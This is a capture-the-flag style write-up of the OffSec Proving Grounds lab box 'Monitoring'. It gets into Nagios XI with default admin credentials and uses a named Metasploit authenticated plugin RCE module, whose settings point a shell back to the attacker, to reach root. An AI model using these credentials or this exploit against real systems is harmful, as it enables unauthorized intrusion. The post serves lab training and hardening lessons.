---
title: "Proving Grounds: Monitoring"
subtitle: "Proving Grounds · Linux · Nagios XI"
date: 2026-12-10T12:00:00+01:00
description: "Nagios XI was running with default credentials. The authenticated plugin command execution exploit gave a shell as root."
tags: ["pg", "offsec", "linux", "nagios", "default-creds"]
aliases: ["/posts/pg-monitoring/"]
draft: false
---
|  |  |
| --- | --- |
| **Platform** | OffSec Proving Grounds |
| **Operating system** | Linux |
| **Skills** | Service enumeration, default credentials, Nagios XI exploit |

## Overview

Monitoring is a simple box built around Nagios XI, the network monitoring tool. It has default credentials and a well-known authenticated command execution exploit.

## Enumeration

The scan showed:

```text
22/tcp   open  ssh
25/tcp   open  smtp     Postfix smtpd
80/tcp   open  http     Apache httpd 2.4.18 (Ubuntu)
389/tcp  open  ldap     OpenLDAP 2.2.X - 2.3.X
443/tcp  open  ssl/http Apache httpd 2.4.18 (Ubuntu)
```

Port 80 served a Nagios XI login page.

## Default credentials

Nagios XI often appears with a default admin account. I tried:

```text
username: nagiosadmin
password: admin
```

It logged in.

At that point I knew the version and the authenticated surface. I searched for a public exploit for Nagios XI.

## Exploit

Metasploit has an authenticated RCE for Nagios XI through the plugin upload/check feature:

```bash
use exploit/linux/http/nagios_xi_plugins_check_plugin_authenticated_rce
set rhost <target>
set password admin
set lhost <your-ip>
exploit
```

The exploit uploaded a plugin through the authenticated admin interface and triggered it. The session came back.

I checked the user context and moved to root:

```bash
id
cd /root
cat flag
```

The shell was already privileged enough to read the root flag.

## Why this works

- Default credentials were never changed.
- The Nagios XI version was vulnerable to an authenticated command injection in the plugin check functionality.
- The web application ran with high privileges.

## What I take from it

- Always try default credentials on admin interfaces: Nagios, Jenkins, Tomcat, phpMyAdmin, Grafana.
- If you find an admin panel, identify the product and version. Authenticated exploits are common.
- Check the process user. A web app running as root turns a web exploit into full compromise.

## What I'd do differently next time

I would confirm the Nagios version from the login page or the `/nagiosxi/` response before running Metasploit, so I can match the right exploit.

Machine: [OffSec Proving Grounds — Monitoring](https://www.offsec.com/labs/)
